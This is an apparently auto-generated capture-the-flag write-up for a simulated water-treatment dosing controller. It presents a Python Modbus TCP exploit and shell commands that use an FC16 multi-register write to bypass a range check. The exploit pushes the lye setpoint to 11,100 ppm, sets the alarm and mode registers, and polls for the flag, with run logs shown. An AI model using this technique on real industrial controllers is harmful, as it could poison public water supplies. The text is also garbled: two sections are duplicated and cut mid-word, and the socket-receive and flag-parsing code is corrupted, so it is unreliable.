# OT#001 — WTP-1 Dosing Station: FC16 validation bypass on a live dosing loop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88812169902AAFEA`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: OT001.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT001.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

OT#001 — 45 points. This is a small water treatment plant's dosing controller, reachable directly over the network. INCIDENTS : In February 2021, an operator at the Oldsmar, Florida water treatment plant watched their mouse move on its own and saw the sodium hydroxide (lye) setpoint jump from 100ppm to 11,100ppm, changed remotely by an unknown party, then caught and reverted before it reached the water supply. In November 2023, the "CyberAv3ngers" group compromised Unitronics PLCs running water booster stations across the US and Israel, reachable directly from the internet with no meaningful access control. Neither incident involved a memory-corruption exploit. Both came down to the same thing: the protocol let anyone with network access change whatever they wanted. The briefing page names the unit WTP-1 Dosing Station, protocol Modbus TCP, payload MBAP header function code, authenticati

## Concept

OT#001 — 45 points. This is a small water treatment plant's dosing controller, reachable directly over the network. INCIDENTS : In February 2021, an operator at the Oldsmar, Florida water treatment plant watched their mouse move on its own and saw the sodium hydroxide (lye) setpoint jump from 100ppm to 11,100ppm, changed remotely by an unknown party, then caught and reverted before it reached the water supply. In November 2023, the "CyberAv3ngers" group compromised Unitronics PLCs running water booster stations across the US and Israel, reachable directly from the internet with no meaningful access control. Neither incident involved a memory-corruption exploit. Both came down to the same thing: the protocol let anyone with network access change whatever they wanted. The briefing page names the unit WTP-1 Dosing Station, protocol Modbus TCP, payload MBAP header function code, authenticati

## Objective

Reproduce the documented solution for OT#001 — WTP-1 Dosing Station: FC16 validation bypass on a live dosing loop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Incident log
- 1. Write the setpoint through the multi-register path
- 2. Read back the incident log
- Exploit code

## Tools

python

## Phases

### analysis: Incident log

Registers 100–118 are ordinary writable storage that the controller overwrites with an ASCII log while the hazard is active. Each register carries one character in its high byte, so the region has to be decoded big-endian: The little-endian reading is visibly mangled, which settles the byte order. The string is 37 characters plus a NUL, filling registers 100 through 118. The log is not static data. It is written only while PV is sustained above the safe range, and it is cleared when the setpoint

**Expected:** big-endian:    '<REDACTED_FLAG>\x00'
little-endian: '<REDACTED_FLAG>'

### analysis: 1. Write the setpoint through the multi-register path

One FC16 PDU writes the setpoint, the process value, the alarm flag and the mode register at once. Because the quantity is 4, the range check never runs. The response is the normal FC16 echo (addr=0, qty=4); PV climbs from 1850 to 11100 ppm within a few seconds and the over-range alarm asserts.

```bash
python mb.py --host {target_ip} --port 6000 wmulti --addr 0 --values 11100,0,1,1
```

### analysis: 2. Read back the incident log

After roughly 12.6 s of sustained over-range dosing the controller writes the flag into registers 100–118. Polling the whole 256-register space and decoding it big-endian is more robust than reading a fixed window, because the log appears asynchronously.

```bash
python mb.py --host {target_ip} --port 6000 read --fc 3 --addr 100 --qty 20
```

### exploitation: Exploit code

Self-contained; no third-party Modbus library.

```python
#!/usr/bin/env python3
"""OT#001 - WTP-1 dosing station: FC16 range-check bypass + incident-log read."""
import socket, struct, time

HOST, PORT, UNIT = "{target_ip}", 6000, 1
SP, PV, ALARM, MODE = 0, 1, 2, 3

class Modbus:
    def __init__(self, host, port, unit=1, timeout=4.0):
        self.s = socket.create_connection((host, port), timeout)
        self.s.settimeout(timeout)
        self.unit, self.tx = unit, 0

    def _recv(self, n):
        buf = b""
        while len(buf) HHHB", self.tx, 0, len(pdu) + 1, self.unit) + pdu)
        head = self._recv(7)
        body = self._recv(struct.unpack(">H", head[4:6])[0] - 1)
        if body[0] & 0x80:
            raise RuntimeError("exception code 0x%02x" % body[1])
        return body[1:]

    def read(self, addr, qty):
        d = self.req(struct.pack(">BHH", 3, addr, qty))
        return list(struct.unpack(">%dH" % (d[0] // 2), d[1:1 + d[0]]))

    def write_single(self, addr, value):          # FC6  - applies the 200 ppm check
        return self.req(struct.pack(">BHH", 6, addr, value))

    def write_multi(self, addr, values):          # FC16 - qty>1 skips the check
        body = struct.pack(">%dH" % len(values), *values)
        return self.req(struct.pack(">BHHB", 16, addr, len(values), len(body)) + body)

def snapshot(c, n=256):
    regs = []
    for start in range(0, n, 125):
        regs += c.read(start, min(125, n - start))
    return regs

def flag_of(regs):
    text = b"".join(struct.pack(">H", r) for r in regs).decode("latin-1")
    i = text.find("<REDACTED_FLAG>", i)
    return text[i:j + 1] if i >= 0 and j > i else None

c = Modbus(HOST, PORT, UNIT)
print("baseline:", [(a, v) for a, v in enumerate(snapshot(c)) if v])

try:
    c.write_single(SP, 11100)
except RuntimeError as e:
    print("FC6  SP=11100 rejected: %s" % e)

t0 = time.time()
c.write_multi(SP, [11100, 0, 1, 1])      # SP, PV, ALARM, MODE in one PDU
print("FC16 SP,PV,ALARM,MODE = 11100,0,1,1 -> accepted")

regs = snapshot(c)
while time.time() - t0 < 90:
    regs = snapshot(c)
    f = flag_of(regs)
    print("t+%05.1fs SP=%s PV=%s alarm=%s flag=%s"
          % (time.time() - t0, regs[0], regs[1], regs[2], f))
    if f:
        break
    time.sleep(2.5)

print("regs 100..118:", regs[100:119])

c.write_multi(SP, [0, 0, 0, 1])          # leave the plant as we found it
time.sleep(10)
print("restored:", [(a, v) for a, v in enumerate(snapshot(c)) if v])
```

### analysis: Result

First capture, polling every 4 s. The arm: line is the FC16 echo (addr=0, qty=4): Re-armed from a clean baseline, polling every 2.5 s: Third run, polling every 5 s, to measure the latch and confirm nothing trips the plant back (excerpt; the loop polled continuously to t+170.9 s): The flag appears at t+12.6 s from the first run of the measurement loop and at t+10.6 s from the 2.5 s poll; both are the same latch, sampled at different granularity. No automatic trip occurred within 180 s — the log p

**Expected:** arm: ('ok', b'\x00\x00\x00\x04')
t+001s [(0, 11100), (1, 1850), (2, 1), (3, 1)]
t+005s [(0, 11100), (1, 10930), (2, 1), (3, 1)]
t+010s [(0, 11100), (1, 11096), (2, 1), (3, 1), (100, 17236), (101, 18043), (102, 24889), (103, 13668), (104, 13412), (105, 25136), (106, 12597), (107, 14436), (108, 14643), (109, 25186), (110, 25912), (111, 25651), (112, 12857), (113, 12386), (114, 13616), (115, 13157), (116, 14132), (117, 13111), (118, 32000)]  *** FLAG: ['<REDACTED_FLAG>']
...
arm: ('ok', b'\x00\x00\x00\x04')
  t+001.1s SP=11100 PV=1850 alarm=1 flag=False
t+010.6s FLAG appears: <REDACTED_FLAG>
  t+010.6s SP=11100 PV=11098 alarm=1 flag=True
...
arm: ('ok', b'\x00\x00\x00\x04')
  t+000.6s SP=11100 PV=1850 alarm=1 flag=False
  t+018.2s SP=11100 PV=11100 alarm=1 flag=True
  t+035.1s SP=11100 PV=11100 alarm=1 flag=True
  t+170.9s SP=11100 PV=11100 alarm=1 flag=True

first_flag_at=12.6s  sp_reset_at=>180s(not observed)  max_pv=11100
...
big-endian: '<REDACTED_FLAG>\x00'
little-endian: '<REDACTED_FLAG>'
...
before: ('ok', b'\x00\x00\x00\x04')
t+00s SP=0 PV=0 alarm=0 reg3=1 flag=None
t+06s SP=0 PV=0 alar

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `OT001.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/OT001.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
